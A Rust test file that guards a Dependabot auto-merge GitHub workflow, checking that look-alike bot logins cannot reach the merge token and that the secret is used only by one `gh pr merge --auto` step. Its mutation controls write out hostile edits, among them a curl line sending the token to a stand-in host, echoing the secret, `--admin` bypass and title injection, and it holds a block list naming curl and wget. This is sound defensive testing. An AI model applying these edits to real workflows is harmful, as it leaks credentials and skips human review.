//! The Dependabot merge workflow, held to what it promises the people and programs that meet it.
//!
//! Source: `.github/workflows/dependabot-merge.yml` hands a merge-capable secret to a runner
//! for each pull request whose author looks like the bot, and queues that pull request with
//! no human. The workflow is a condition and eight lines of shell, so nothing else in the
//! gate reads it as more than text: a condition that stops meaning "the bot wrote this", a
//! second place the secret is named, a title spliced into the script, or a missing timeout
//! all keep every YAML check green.
//!
//! This file holds the two promises about who reaches the token: only a pull request the bot
//! authored runs the job, and the secret is named once, in one `gh` step's environment, with
//! no pull request text able to steer that step. `sim_dependabot_merge_bounds` holds the
//! group, the triggers, the time bound and the dependency hold; `sim_dependabot_merge_run`
//! runs the script; `sim_dependabot_merge_gate` drives the gate's binary over the file.
//!
//! The condition is evaluated over events written for the story, so a rewrite of it that
//! keeps the promise stays green.

use crate::gh_expr::{Ctx, Val, condition, put};
use crate::replay::{Failure, refuse, replay_sweep};
use crate::sim::Rng;
use crate::workflow_text::{
    self, Pair, Step, Verdict, children, code, indent, items, job_field, jobs_of, quiet, row_at,
    rows_of, site, step_field, step_of, unquote,
};

/// The workflow under test, relative to the repository root.
pub(crate) const FILE: &str = ".github/workflows/dependabot-merge.yml";

/// The author the job is for.
pub(crate) const BOT: &str = "dependabot[bot]";

/// The committed workflow's text.
pub(crate) fn committed() -> Result<String, Failure> {
    match workflow_text::committed()?.remove(FILE) {
        Some(text) => Ok(text),
        None => refuse(format!("{FILE} is not in the committed tree")),
    }
}

/// `text` with the first `from` replaced by `to`; a control whose text is not there proves nothing.
pub(crate) fn swapped(text: &str, from: &str, to: &str) -> Result<String, Failure> {
    if text.contains(from) {
        Ok(text.replacen(from, to, 1))
    } else {
        refuse(format!("the text a control mutates is not there: {from:?}"))
    }
}

/// How much of an event looks like the bot while the author is somebody else.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Decoy {
    /// The author acting alone: the actor, the triggering actor and the sender are the author.
    Bare,
    /// The actor, the triggering actor and the sender are the bot.
    Actor,
    /// Every field a reader might look at says bot: branch, title, body, labels.
    Everything,
}

/// A pull request event authored by `login`.
pub(crate) fn pull_request_event(login: &str, number: i64, decoy: Decoy) -> Ctx {
    let mut ctx = Ctx::new();
    put(&mut ctx, "github.event_name", "pull_request");
    put(&mut ctx, "github.event.pull_request.user.login", login);
    ctx.insert(
        "github.event.pull_request.number".to_owned(),
        Val::Num(number),
    );
    let actor = if decoy == Decoy::Bare { login } else { BOT };
    for path in [
        "github.actor",
        "github.triggering_actor",
        "github.event.sender.login",
    ] {
        put(&mut ctx, path, actor);
    }
    if decoy == Decoy::Everything {
        for path in [
            "github.head_ref",
            "github.event.pull_request.head.ref",
            "github.event.pull_request.title",
            "github.event.pull_request.body",
            "github.event.pull_request.head.user.login",
            "github.event.pull_request.labels.0.name",
        ] {
            put(&mut ctx, path, "dependabot/cargo/serde-1.0.999");
        }
        put(&mut ctx, "github.event.pull_request.user.type", "Bot");
    }
    ctx
}

/// Fail unless `guard` over `event` gives `expect`.
fn ensure_runs(guard: &str, event: &Ctx, expect: bool, story: &str) -> Verdict {
    let ran = condition(guard, event)?;
    if ran == expect {
        Ok(())
    } else {
        refuse(format!(
            "{story}: `if: {guard}` gave {ran}, the promise is {expect}"
        ))
    }
}

/// The `if:` of the one job that holds the token.
fn job_condition(text: &str) -> Result<String, Failure> {
    let rows = rows_of(text);
    let jobs = jobs_of(&rows);
    let (Some(job), 1) = (jobs.first(), jobs.len()) else {
        return refuse(format!(
            "the workflow must have one job, it has {}",
            jobs.len()
        ));
    };
    match job_field(&rows, job, "if") {
        Some((_, value)) if value.starts_with('>') || value.starts_with('|') => {
            refuse("the condition is a block scalar, which this reader does not follow")
        }
        Some((_, value)) => Ok(value),
        None => refuse("the job has no `if:`: every pull request would reach the token"),
    }
}

/// Spellings of the bot's name that a person, a script or a fork could hold.
const NEAR_BOTS: [&str; 22] = [
    "dependabot",
    "dependabot[bot]x",
    "xdependabot[bot]",
    "dependabot[bot] ",
    " dependabot[bot]",
    "dependabot[bot]\n",
    "dependabot-preview[bot]",
    "dependabot[bot]\u{200b}",
    "dependabot\u{200b}[bot]",
    "d\u{0435}pendabot[bot]",
    "dependab\u{043e}t[bot]",
    "\u{ff44}ependabot[bot]",
    "dependabot[bot",
    "dependabot]bot[",
    "dependabot.bot",
    "dependabot-bot",
    "not-dependabot[bot]",
    "app/dependabot",
    "dependabot\\[bot\\]",
    "github-actions[bot]",
    "renovate[bot]",
    "",
];

/// A login a seed makes by damaging the bot's name once.
fn damaged_login(rng: &mut Rng) -> Result<String, Failure> {
    const SPICE: [char; 12] = [
        '\u{200b}', '\u{0430}', '\u{ff44}', '\u{0131}', ' ', '\n', '-', '[', ']', '.', '*', '\'',
    ];
    let mut chars: Vec<char> = BOT.chars().collect();
    let at = usize::try_from(rng.below(u32::try_from(chars.len())?))?;
    let spice = *rng.pick_named("spice", &SPICE)?;
    match rng.below(5) {
        0 => {
            chars = chars
                .into_iter()
                .enumerate()
                .filter(|&(index, _)| index != at)
                .map(|(_, ch)| ch)
                .collect();
        }
        1 => chars.insert(at, spice),
        2 => {
            if let Some(slot) = chars.get_mut(at) {
                *slot = spice;
            }
        }
        3 => chars.push(spice),
        _ => chars.insert(0, spice),
    }
    Ok(chars.into_iter().collect())
}

#[test]
fn sim_only_a_pull_request_the_bot_authored_reaches_the_merge_token() -> Verdict {
    // A person opens a pull request from a branch called dependabot/cargo/x with the bot's title
    // while somebody else is the author; a login differs from the bot's by one zero-width space;
    // an event with no author at all: none may run the job that holds a merge-capable secret.
    let text = committed()?;
    let guard = job_condition(&text)?;
    let own = pull_request_event(BOT, 7, Decoy::Bare);
    ensure_runs(&guard, &own, true, "the bot's own pull request")?;
    let acting = pull_request_event(BOT, 7, Decoy::Actor);
    ensure_runs(&guard, &acting, true, "the bot's pull request, bot acting")?;
    ensure_runs(&guard, &Ctx::new(), false, "an event with no pull request")?;
    for login in NEAR_BOTS {
        for decoy in [Decoy::Bare, Decoy::Actor, Decoy::Everything] {
            let event = pull_request_event(login, 8, decoy);
            ensure_runs(
                &guard,
                &event,
                false,
                &format!("author {login:?}, {decoy:?}"),
            )?;
        }
    }
    let mut nameless = pull_request_event("mallory", 9, Decoy::Everything);
    nameless.remove("github.event.pull_request.user.login");
    ensure_runs(
        &guard,
        &nameless,
        false,
        "a pull request with no author field",
    )?;
    let open = swapped(&text, " == 'dependabot[bot]'", "")?;
    let lax = job_condition(&open)?;
    if condition(&lax, &pull_request_event("mallory", 9, Decoy::Actor))?
        == condition(&guard, &pull_request_event("mallory", 9, Decoy::Actor))?
    {
        return refuse("the reader cannot tell a condition that admits everyone");
    }
    replay_sweep("who may enqueue", 128, |rng, trace| {
        let login = if rng.coin() {
            damaged_login(rng)?
        } else {
            let pool = [
                'a', 'b', 'd', 'e', 'o', 't', '[', ']', '-', '_', 'D', 'B', '\u{200b}',
            ];
            let mut made = String::new();
            for _ in 0..rng.between(0, 24) {
                made.push(*rng.pick_named("login characters", &pool)?);
            }
            made
        };
        let decoys = [Decoy::Bare, Decoy::Actor, Decoy::Everything];
        let decoy = *rng.pick_named("decoys", &decoys)?;
        let number = i64::from(rng.between(1, 100_000));
        let ran = condition(&guard, &pull_request_event(&login, number, decoy))?;
        // Case alone is the one difference the expression language itself ignores; the
        // answer for the bot's name in capitals is the language's, so it is not asserted.
        let case_only = login != BOT && login.eq_ignore_ascii_case(BOT);
        if !case_only && ran != (login == BOT) {
            return refuse(format!(
                "author {login:?} with {decoy:?}: the job ran = {ran}"
            ));
        }
        trace.record(&login);
        trace.record_number("ran", u8::from(ran));
        Ok(())
    })
}

#[test]
fn sim_a_person_pushing_to_the_bots_branch_does_not_reach_the_merge_token() -> Verdict {
    // A maintainer pushes a fix onto a Dependabot branch: the author is still the bot, but the
    // push is the person's, so the merge waits for a person to queue it. The control drops the
    // actor half of the guard and must then let the push through, or the test sees nothing.
    let text = committed()?;
    let guard = job_condition(&text)?;
    let mut pushed = pull_request_event(BOT, 11, Decoy::Bare);
    for path in [
        "github.actor",
        "github.triggering_actor",
        "github.event.sender.login",
    ] {
        put(&mut pushed, path, "alice");
    }
    ensure_runs(
        &guard,
        &pushed,
        false,
        "a person's push to the bot's branch",
    )?;
    let author_only = swapped(&text, " && github.actor == 'dependabot[bot]'", "")?;
    ensure_runs(
        &job_condition(&author_only)?,
        &pushed,
        true,
        "the guard without its actor half",
    )
}

// -- the token ---------------------------------------------------------------------------

/// Each expression the file may hold, and the key of the only row it may sit on.
const EXPRESSIONS: [(&str, &str); 3] = [
    ("github.event.pull_request.number", "group"),
    ("secrets.DEPENDABOT_MERGE_TOKEN", "GH_TOKEN"),
    ("github.event.pull_request.html_url", "PR"),
];

/// The first words a line of the step's script may start with.
const COMMANDS: [&str; 6] = ["if", "then", "fi", "echo", "exit", "gh"];

/// The top-level keys the file may have.
const TOP_KEYS: [&str; 5] = ["name", "on", "permissions", "concurrency", "jobs"];

/// The keys the job may have.
const JOB_KEYS: [&str; 6] = [
    "name",
    "if",
    "runs-on",
    "timeout-minutes",
    "steps",
    "permissions",
];

/// The keys the step may have.
const STEP_KEYS: [&str; 4] = ["name", "env", "run", "shell"];

/// A word that must never reach the script.
const BANNED: [&str; 7] = [
    "--admin",
    "--force",
    "--delete-branch",
    "eval",
    "curl",
    "wget",
    "xargs",
];

/// One problem, led by `[file:line]`.
fn flag(row: usize, cause: &str) -> String {
    format!("{} {cause}", site(FILE, row.saturating_add(1)))
}

/// The key of a row and its value, when the row is `key: value`.
fn key_of(row: &str) -> Option<(String, String)> {
    let body = code(row).trim_start();
    let (name, value) = body.split_once(':')?;
    let plain = !name.is_empty()
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_'));
    (plain && (value.is_empty() || value.starts_with(' ')))
        .then(|| (name.to_owned(), unquote(value)))
}

/// The keys of a step, with their rows.
fn step_keys(rows: &[&str], step: &Step) -> Vec<Pair> {
    let mut found = Vec::new();
    for index in step.start..step.end {
        let row = row_at(rows, index);
        let body = code(row).trim_start();
        let (col, text) = match body.strip_prefix("- ") {
            Some(inner) if index == step.start => (indent(row).saturating_add(2), inner),
            _ => (indent(row), body),
        };
        if !quiet(row)
            && col == step.col
            && let Some((name, value)) = key_of(text)
        {
            found.push((index, name, value));
        }
    }
    found
}

/// Every step of every job.
fn steps_of(rows: &[&str]) -> Vec<Step> {
    let mut found = Vec::new();
    for job in jobs_of(rows) {
        if let Some((at, _)) = job_field(rows, &job, "steps") {
            for (index, _) in items(rows, at, 4) {
                found.push(step_of(rows, index));
            }
        }
    }
    found
}

/// The script of the one step that has one, dedented, with the row it starts on.
pub(crate) fn run_script(text: &str) -> Result<(usize, String), Failure> {
    let rows = rows_of(text);
    let mut scripts = Vec::new();
    for step in steps_of(&rows) {
        let Some((at, value)) = step_field(&rows, &step, "run") else {
            continue;
        };
        let body: Vec<&str> = (at.saturating_add(1)..step.end)
            .map(|index| row_at(&rows, index))
            .filter(|row| !row.trim().is_empty())
            .collect();
        let base = body.iter().map(|row| indent(row)).min();
        if !value.starts_with('|') {
            scripts.push((at, format!("{value}\n")));
        } else if let Some(cut) = base {
            let lines: Vec<&str> = body.iter().filter_map(|row| row.get(cut..)).collect();
            scripts.push((at, format!("{}\n", lines.join("\n"))));
        }
    }
    let count = scripts.len();
    if count == 1
        && let Some(only) = scripts.into_iter().next()
    {
        return Ok(only);
    }
    refuse(format!(
        "the workflow must have one `run:` script, it has {count}"
    ))
}

/// Why the token could be read by something other than one `gh` step, or why text of a
/// pull request could steer that step.
fn token_problems(text: &str) -> Result<Vec<String>, Failure> {
    let rows = rows_of(text);
    let mut out = Vec::new();
    for (at, row) in rows.iter().enumerate() {
        if quiet(row) {
            continue;
        }
        if indent(row) == 0
            && let Some((name, _)) = key_of(row)
            && !TOP_KEYS.contains(&name.as_str())
        {
            out.push(flag(
                at,
                &format!("the top-level key `{name}` reaches every job"),
            ));
        }
        let owner = key_of(row).map(|(key, _)| key);
        let mut rest: &str = row;
        while let Some((_, tail)) = rest.split_once("${{") {
            let Some((expression, after)) = tail.split_once("}}") else {
                out.push(flag(at, "an expression is not closed"));
                break;
            };
            let name = expression.trim();
            if !EXPRESSIONS
                .iter()
                .any(|&(allowed, key)| allowed == name && owner.as_deref() == Some(key))
            {
                out.push(flag(
                    at,
                    &format!("`${{{{ {name} }}}}` may not be read on this row"),
                ));
            }
            rest = after;
        }
    }
    let secrets = rows
        .iter()
        .filter(|row| !quiet(row) && row.contains("secrets."))
        .count();
    let (script_at, script) = run_script(text)?;
    if secrets != 1 {
        out.push(flag(
            script_at,
            &format!("the secret is named on {secrets} rows, not one"),
        ));
    }
    for job in jobs_of(&rows) {
        for index in job.start.saturating_add(1)..job.end {
            let row = row_at(&rows, index);
            if !quiet(row)
                && indent(row) == 4
                && let Some((name, _)) = key_of(row)
                && !JOB_KEYS.contains(&name.as_str())
            {
                out.push(flag(
                    index,
                    &format!("the job key `{name}` is outside what the job needs"),
                ));
            }
        }
    }
    for step in steps_of(&rows) {
        for (index, name, value) in step_keys(&rows, &step) {
            if !STEP_KEYS.contains(&name.as_str()) {
                out.push(flag(
                    index,
                    &format!("the step key `{name}` is outside what the step needs"),
                ));
            }
            if name == "shell" && !value.starts_with("bash") {
                out.push(flag(index, &format!("the step runs under `{value}`")));
            }
        }
        if let Some((at, _)) = step_field(&rows, &step, "env") {
            for (index, name, _) in children(&rows, at, step.col) {
                if name != "GH_TOKEN" && name != "PR" {
                    out.push(flag(
                        index,
                        &format!("the variable `{name}` is outside what the step needs"),
                    ));
                }
            }
        }
    }
    out.extend(script_problems(script_at, &script));
    Ok(out)
}

/// Why the script is not an empty-secret guard and one `gh pr merge --auto -- "${PR}"`.
fn script_problems(at: usize, script: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut merges = 0_usize;
    for line in script
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty())
    {
        let words: Vec<&str> = line.split_whitespace().collect();
        let first = words.first().copied();
        if !first.is_some_and(|word| COMMANDS.contains(&word)) {
            out.push(flag(
                at,
                &format!("the script runs `{line}`, not the guard or `gh`"),
            ));
        }
        if line.contains("GH_TOKEN") && line != r#"if [ -z "${GH_TOKEN//[[:space:]]/}" ]; then"# {
            out.push(flag(
                at,
                &format!("`{line}` reads the token outside the empty-secret guard"),
            ));
        }
        if first == Some("gh") {
            merges = merges.saturating_add(1);
            if words.get(1..3) != Some(&["pr", "merge"][..]) {
                out.push(flag(at, &format!("`{line}` is not a `gh pr merge`")));
            }
            if !words.contains(&"--auto") {
                out.push(flag(
                    at,
                    &format!("`{line}` merges now, not when the checks pass"),
                ));
            }
            if words.last() != Some(&r#""${PR}""#) {
                out.push(flag(
                    at,
                    &format!("`{line}` does not end in the quoted address"),
                ));
            }
        }
        for word in words.iter().filter(|word| BANNED.contains(word)) {
            out.push(flag(at, &format!("`{line}` carries `{word}`")));
        }
    }
    if merges != 1 {
        out.push(flag(
            at,
            &format!("the script makes {merges} merge calls, not one"),
        ));
    }
    out
}

/// The control texts: each one a way the token reaches more than the one `gh` call.
fn token_controls(text: &str) -> Result<Vec<(&'static str, String)>, Failure> {
    let merge = r#"gh pr merge --auto -- "${PR}""#;
    let secret = "${{ secrets.DEPENDABOT_MERGE_TOKEN }}";
    let timeout = "    timeout-minutes: 5\n";
    let after = |extra: &str| swapped(text, merge, &format!("{merge}\n          {extra}"));
    let job_env = format!("{timeout}    env:\n      GH_TOKEN: {secret}\n");
    let flow_env = format!("permissions: {{}}\nenv:\n  GH_TOKEN: {secret}\n");
    let title = "echo \"${{ github.event.pull_request.title }}\"";
    Ok(vec![
        (
            "the secret in the job's environment",
            swapped(text, timeout, &job_env)?,
        ),
        (
            "the secret in the workflow's environment",
            swapped(text, "permissions: {}\n", &flow_env)?,
        ),
        (
            "a third-party action given the secret",
            format!(
                "{text}      - uses: acme/notify@v1\n        with:\n          token: {secret}\n"
            ),
        ),
        (
            "a checkout of the pull request",
            swapped(
                text,
                "    steps:\n",
                "    steps:\n      - uses: actions/checkout@v7.0.1\n",
            )?,
        ),
        (
            "a title spliced into the script",
            swapped(text, merge, &format!("{title}\n          {merge}"))?,
        ),
        (
            "the branch name spliced into the call",
            swapped(text, merge, "gh pr merge --auto ${{ github.head_ref }}")?,
        ),
        (
            "the bypass flag",
            swapped(text, merge, r#"gh pr merge --auto --admin "${PR}""#)?,
        ),
        (
            "a merge now, not when the checks pass",
            swapped(text, merge, r#"gh pr merge "${PR}""#)?,
        ),
        (
            "an unquoted address",
            swapped(text, merge, "gh pr merge --auto ${PR}")?,
        ),
        ("a retry", after(merge)?),
        (
            "the secret sent elsewhere",
            after(r#"curl -d "${GH_TOKEN}" https://example.invalid"#)?,
        ),
        ("the secret echoed", after(r#"echo "${GH_TOKEN}""#)?),
        (
            "a trace of every command",
            swapped(
                text,
                "          if [ -z",
                "          set -x\n          if [ -z",
            )?,
        ),
        (
            "every secret handed to a called workflow",
            swapped(text, timeout, &format!("{timeout}    secrets: inherit\n"))?,
        ),
        (
            "a failed merge swallowed",
            swapped(
                text,
                "        run: |\n",
                "        continue-on-error: true\n        run: |\n",
            )?,
        ),
        (
            "a variable that loads a file",
            swapped(
                text,
                "          PR: ",
                "          BASH_ENV: /tmp/x\n          PR: ",
            )?,
        ),
    ])
}

#[test]
fn sim_the_merge_token_is_named_once_and_only_one_gh_step_holds_it() -> Verdict {
    // An agent "fixes" a failing run by moving the secret to the job's env, adding a notify
    // action that takes it as an input, splicing the title into the script, or adding --admin
    // to get past a red check: each is the token reaching more than the one `gh` call.
    let text = committed()?;
    let clean = token_problems(&text)?;
    if !clean.is_empty() {
        return refuse(format!(
            "the committed workflow already breaks it: {clean:?}"
        ));
    }
    for (story, broken) in token_controls(&text)? {
        let found = token_problems(&broken)?;
        if found.is_empty() {
            return refuse(format!("{story}: nothing was refused"));
        }
        if let Some(bare) = found
            .iter()
            .find(|problem| !problem.starts_with("[.github/"))
        {
            return refuse(format!("{story}: `{bare}` names no line"));
        }
    }
    Ok(())
}
